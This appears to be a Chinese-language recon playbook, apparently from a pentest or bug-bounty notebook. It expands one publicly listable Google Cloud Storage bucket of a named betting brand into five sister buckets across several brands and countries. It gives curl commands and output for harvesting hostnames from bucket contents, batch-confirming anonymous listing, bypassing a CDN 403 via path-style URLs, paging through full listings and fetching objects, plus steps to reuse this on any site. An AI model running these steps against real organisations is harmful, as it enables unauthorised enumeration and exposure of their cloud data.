# 域名型 GCS 桶姊妹域批量繁殖：从单桶匿名 list 扩到整个品牌族

## 摘要
域名型 GCS 桶（bucket 名 = 完整 host，如 `hl.<brand>.com`）的
`allUsers storage.objects.list` 往往由同一前端/运维团队按同一模板批量下发。
一旦确认其中一个桶匿名可列，就可以从**该桶自己的内容**里反查出全部姊妹桶：

- `/landing/sitemap-index.xml`（站点地图索引，直接列出各国/各品牌站点 host）
- `/landing/index.html`、`/landing/main.*.esm.js`（主 bundle 里的 host / apiBase 列表）

本例：由 `hl.premierbet.com` 衍生出 5 个同级桶，跨 **4 个根域 / 3 个品牌**：
```
hl.premierbet.co.ao   （安哥拉国家站）
hl.premierbet.co.tz   （坦桑尼亚国家站）
hl.premierbet.co.mz   （莫桑比克国家站）
hl.mercurybet.com     （兄弟品牌 mercurybet）
hl.guineegames.com    （兄弟品牌 guineegames）
```
5 个桶全部对匿名 `ListBucket` 开放，零凭据一次 GET 即返回 `<ListBucketResult>` 与
`desktop/*.esm.js` 构建产物键名（`IsTruncated=true`）。
价值不在单桶，而在**定性从"某个桶配错了"升级为"整套多品牌分发模板都配错了"**。

与同族条目的关系：
- `gcs-hl-premierbet-bucket-anon-list-get-spa-build-artifacts-2`（hl.premierbet.com 本体）
  讲的是 CF 前置 403 → `storage.googleapis.com` path-style 绕过的判据与全量导出；
- 本条讲的是**资产繁殖**：从一个可读桶反查并批量验证姊妹域名型桶。
两者组合：先用本体条目打通入口，再用本条把面铺开。

## 前置条件
- 零 Cookie / 零 Authorization / 零签名，全程只读 GET（不要 PUT/DELETE 探写）。
- 能访问 `storage.googleapis.com:443`；本机有系统代理时一律 `--noproxy '*'`，
  mitm 会改写/截断 XML、篡改 content-length，直接污染判定。
- 已有一个"已知可读"的域名型桶作为种子；桶名 = 该静态子域的完整 host。
- 桶 ACL 授予 `allUsers storage.objects.list`（可列）；`get` 是否同开要单独抽样确认。

## 步骤

### 1) 从种子桶反查姊妹 host（关键一步，别靠猜）
```bash
SEED=https://storage.googleapis.com/hl.premierbet.com

# 1.1 站点地图索引：最直接，通常一国一条 <loc>
curl -s --noproxy '*' "$SEED/landing/sitemap-index.xml" \
  | grep -oE 'https?://[A-Za-z0-9._-]+' | sort -u

# 1.2 landing 首页 / 主 bundle 里的 host 列表
curl -s --noproxy '*' "$SEED/landing/index.html" | grep -oE 'hl\.[a-z0-9.-]+' | sort -u
curl -s --noproxy '*' "$SEED/landing/main."*.esm.js \
  | grep -oE '[a-z0-9-]+\.(com|net|co\.[a-z]{2})' | sort -u
```
命中的形如 `<prefix>.<brand>.<tld>` / `<prefix>.<brand>.co.<cc>` 都是候选域名型桶名。
优先收：同前缀不同国家码、同前缀不同品牌根域。

### 2) 批量一发定性（同一模式打 path-style）
```bash
for h in hl.premierbet.co.ao hl.premierbet.co.tz hl.premierbet.co.mz \
         hl.mercurybet.com hl.guineegames.com ; do
  printf '%-24s ' "$h"
  curl -s --noproxy '*' -o /tmp/b.xml -w '%{http_code} %{content_type} ' \
       "https://storage.googleapis.com/$h/?max-keys=3"
  grep -o '<IsTruncated>[^<]*' /tmp/b.xml | head -1
done
```
期望回显（5/5 一致）：
```
hl.premierbet.co.ao     200 application/xml <IsTruncated>true
hl.premierbet.co.tz     200 application/xml <IsTruncated>true
hl.premierbet.co.mz     200 application/xml <IsTruncated>true
hl.mercurybet.com       200 application/xml <IsTruncated>true
hl.guineegames.com      200 application/xml <IsTruncated>true
```
XML 骨架：
```xml
<ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
  <Name>hl.premierbet.co.ao</Name>
  <Prefix></Prefix><Marker></Marker>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>desktop/1043.3dcc4b3738c801a1.esm.js</Key>…
</ListBucketResult>
```

### 3) 阴性对照（必做）
```bash
curl -s --noproxy '*' -o - -w '\n%{http_code}\n' \
  'https://storage.googleapis.com/zzq-nonexist-bucket-9f3a/?max-keys=1'
# HTTP 404
# <Error><Code>NoSuchBucket</Code><Message>The specified bucket does not exist.</Message></Error>

# 同桶不存在键 → 404 NoSuchKey
curl -s --noproxy '*' -o - -w '\n%{http_code}\n' \
  'https://storage.googleapis.com/hl.mercurybet.com/__no_such_key__.js'
# <Code>NoSuchKey</Code>
```
两个报错语义正常 → 证明不是"任意桶名都回 200"的 catch-all 假象。

### 4) list+get 同开抽样
```bash
# 键必须来自 list 结果（esm.js 带构建 hash，不能猜）
curl -s --noproxy '*' -D - -o /dev/null \
  'https://storage.googleapis.com/hl.mercurybet.com/desktop/1043.3dcc4b3738c801a1.esm.js'
# HTTP 200, content-type: text/javascript, 内容为 webpack chunk
```

### 5) 全量翻页（需要枚举时）
XML v1 语义：`max-keys=1000` + 上一页 `NextMarker` 作 `marker`，直到 `IsTruncated=false`。
不要用 `?list-type=2` 判定该族桶（v1/v2 行为不同，会误判为关闭）。

## 判据表
| 观察 | 判定 |
|---|---|
| 200 + `application/xml` + `<ListBucketResult>` + `<Name>` 与请求 host 一致 | 匿名 ListBucket 成立 |
| `<IsTruncated>true` | 对象数超过本次 max-keys，可继续翻页，非空桶 |
| 键名为 `desktop/*.esm.js` 等真实构建产物 | 是生产静态分发桶，不是占位桶 |
| 多个不同根域/品牌同形返回 | 系统性配置缺陷（模板级），影响面按桶数 × 对象数算 |
| 随机桶 404 `NoSuchBucket`；不存在键 404 `NoSuchKey` | 结果真实，排除 catch-all |
| `AccessDenied`（list）但已知键 GET 200 | list 关、read 开 → 改已知键直读 |
| 返回站点 HTML 首页 | 该 host 只是 CDN 回落，不是桶前端 |

## 常见失败原因
1. **只测域名型前台入口**：`hl.<brand>.com` 可能被 CF 统一 403，必须换
   `https://storage.googleapis.com/<host>/` path-style 再判（详见 hl.premierbet.com 本体条目）。
2. **走系统代理**：XML 被改写/截断 → 一律 `--noproxy '*'`。
3. **靠猜桶名**：国家码/品牌组合太多，猜不中不代表关闭；必须从种子桶的
   `sitemap-index.xml` / 主 bundle host 列表反查。
4. **用 `list-type=2` 判死**：该族桶按 XML v1 语义（`prefix`/`delimiter`/`marker`/`NextMarker`）。
5. **猜对象键**：主 bundle 名带构建 hash，只能 list 后取；固定名（`assets/package.json`、
   `index.html`、`project.json`）可直接拼。
6. **把 `?policy` 当策略泄露**：GCS 会把它当列表参数回键列表，不是桶策略。

## 复用姿势（同类目标）
1. 任意站点先找一台疑似静态子域（`cdn./static./assets./img./hl.` 或带国家码的子域）。
2. `dig` 看是否直达云厂商/CF；path-style 打一发 `GET /?max-keys=3` 定性。
3. 成立后立刻去桶里取 `sitemap-index.xml`、`index.html`、主 bundle → 提取 host 列表。
4. 对 host 列表批量 step 2，一次性把「单点」升级成「品牌族系统性缺陷」，
   报告里按根域/品牌分组列桶，影响面按桶数 × 可读对象算。
5. 再逐桶做内容审计（构建产物 → API 基址 → 各国家后端扩线）。

## 本轮边界
只做**存在性确认**（5 桶 list 200 + IsTruncated=true + 1 个键的 get 抽样），
未对各桶内容做全量列举与下载审计，未测写入。